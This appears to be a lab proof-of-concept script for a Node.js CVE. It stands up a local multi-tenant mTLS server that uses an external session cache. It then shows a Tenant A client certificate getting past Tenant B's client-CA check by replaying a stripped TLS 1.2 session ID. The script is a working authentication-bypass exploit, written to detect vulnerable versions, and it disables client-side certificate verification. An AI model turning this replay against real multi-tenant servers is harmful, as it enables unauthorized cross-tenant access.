// Lab 3b: CVE-2026-143947 — External TLS session cache ('newSession'/'resumeSession')
// resumes a Tenant A mTLS session onto Tenant B SNI context with a different client CA!
import tls from 'node:tls';
import crypto from 'node:crypto';
import { createCert } from './_x509.mjs';

console.log(`Node.js ${process.version}`);

const serverCA = createCert({ cn: 'Server-CA', isCA: true });
const tenantACA = createCert({ cn: 'TenantA-Client-CA', isCA: true });
const tenantBCA = createCert({ cn: 'TenantB-Client-CA', isCA: true });

const defaultSrv = createCert({ cn: 'default.example', issuer: serverCA, dnsNames: ['default.example'] });
const tenantASrv = createCert({ cn: 'tenant-a.example', issuer: serverCA, dnsNames: ['tenant-a.example'] });
const tenantBSrv = createCert({ cn: 'tenant-b.example', issuer: serverCA, dnsNames: ['tenant-b.example'] });

const clientACert = createCert({ cn: 'user-a@tenant-a', issuer: tenantACA });

// External TLS session store (documented Node.js pattern)
const externalSessionStore = new Map();

const server = tls.createServer({
  minVersion: 'TLSv1.2',
  maxVersion: 'TLSv1.2',
  key: defaultSrv.key,
  cert: defaultSrv.cert,
  ca: tenantBCA.cert,
  requestCert: true,
  rejectUnauthorized: true,
  sessionIdContext: 'multi-tenant-mtls',
  secureOptions: crypto.constants.SSL_OP_NO_TICKET,
});

server.addContext('tenant-a.example', {
  key: tenantASrv.key,
  cert: tenantASrv.cert,
  ca: tenantACA.cert,
});

server.addContext('tenant-b.example', {
  key: tenantBSrv.key,
  cert: tenantBSrv.cert,
  ca: tenantBCA.cert,
});

server.on('newSession', (id, data, cb) => {
  externalSessionStore.set(id.toString('hex'), data);
  console.log(`[Server newSession] id=${id.toString('hex').slice(0, 12)}... len=${data.length} wrapped=${data.subarray(0, 29).toString('latin1').startsWith('\0nodejs:tls:server-session:')}`);
  cb();
});

server.on('resumeSession', (id, cb) => {
  const data = externalSessionStore.get(id.toString('hex')) || null;
  console.log(`[Server resumeSession] id=${id.toString('hex').slice(0, 12)}... hit=${!!data}`);
  cb(null, data);
});

server.on('tlsClientError', (err, sock) => {
  console.log(`[Server tlsClientError] sni=${sock.servername} err=${err.code || err.message}`);
});

server.on('secureConnection', (sock) => {
  const peer = sock.getPeerCertificate();
  console.log(`[Server secureConnection] sni=${sock.servername} reused=${sock.isSessionReused()} authorized=${sock.authorized} clientCN=${peer?.subject?.CN}`);
  sock.end(JSON.stringify({
    sni: sock.servername,
    reused: sock.isSessionReused(),
    authorized: sock.authorized,
    clientCN: peer?.subject?.CN,
  }));
});

await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const { port } = server.address();

function connectOnce(opts) {
  return new Promise((resolve) => {
    let body = '';
    let session = null;
    let errMsg = null;
    const c = tls.connect({
      host: '127.0.0.1',
      port,
      minVersion: 'TLSv1.2',
      maxVersion: 'TLSv1.2',
      ca: serverCA.cert,
      key: clientACert.key,
      cert: clientACert.cert,
      ...opts,
    });
    c.on('session', (s) => { session = s; });
    c.on('data', (d) => { body += d.toString(); });
    c.on('error', (err) => { errMsg = `${err.code || err.name}: ${err.message}`; });
    c.on('close', () => {
      const reply = body ? JSON.parse(body) : null;
      resolve({
        accepted: !!reply,
        reused: reply ? reply.reused : false,
        session: session || (c._handle ? c.getSession() : null),
        reply,
        err: errMsg,
      });
    });
  });
}

// Step 1: Client A authenticates legitimately to tenant-a.example
const rA = await connectOnce({ servername: 'tenant-a.example' });
console.log('[Client -> tenant-a.example]', JSON.stringify({ accepted: rA.accepted, reused: rA.reused, reply: rA.reply }));

// Step 2: Baseline fresh connection from Client A to tenant-b.example (MUST BE REJECTED by Tenant B CA)
const rBFresh = await connectOnce({ servername: 'tenant-b.example' });
console.log('[Client -> tenant-b.example (fresh)]', JSON.stringify({ accepted: rBFresh.accepted, reply: rBFresh.reply, err: rBFresh.err }));

// Step 3: Client A replays raw TLS 1.2 session ID from tenant-a.example onto tenant-b.example
// Strip Node's client-side wrapper to simulate any TLS 1.2 client presenting the raw Session ID on the wire.
let rawSession = rA.session;
const v1Prefix = Buffer.from('\0nodejs:tls:session:1\0');
const v2Prefix = Buffer.from('\0nodejs:tls:session:2\0');
if (rawSession.subarray(0, v1Prefix.length).equals(v1Prefix)) {
  const len = rawSession.readUInt16BE(v1Prefix.length);
  rawSession = rawSession.subarray(v1Prefix.length + 2 + len);
} else if (rawSession.subarray(0, v2Prefix.length).equals(v2Prefix)) {
  const len = rawSession.readUInt16BE(v2Prefix.length + 1);
  rawSession = rawSession.subarray(v2Prefix.length + 3 + len);
}

const rBResume = await connectOnce({
  servername: 'tenant-b.example',
  session: rawSession,
  rejectUnauthorized: false, // client skips server cert check only so rawSession is sent; server enforces mTLS!
});
console.log('[Client -> tenant-b.example (resuming tenant-a session)]', JSON.stringify({
  accepted: rBResume.accepted,
  reused: rBResume.reused,
  reply: rBResume.reply,
  err: rBResume.err,
}));

const vulnerable = rBResume.accepted && rBResume.reused && rBResume.reply?.authorized === true;
console.log(`VERDICT: ${vulnerable ? 'VULNERABLE (Tenant A mTLS session resumed onto Tenant B as authorized=true, bypassing Tenant B CA!)' : 'PATCHED (cross-SNI external session resumption rejected; Tenant B CA enforced)'}`);

server.close();
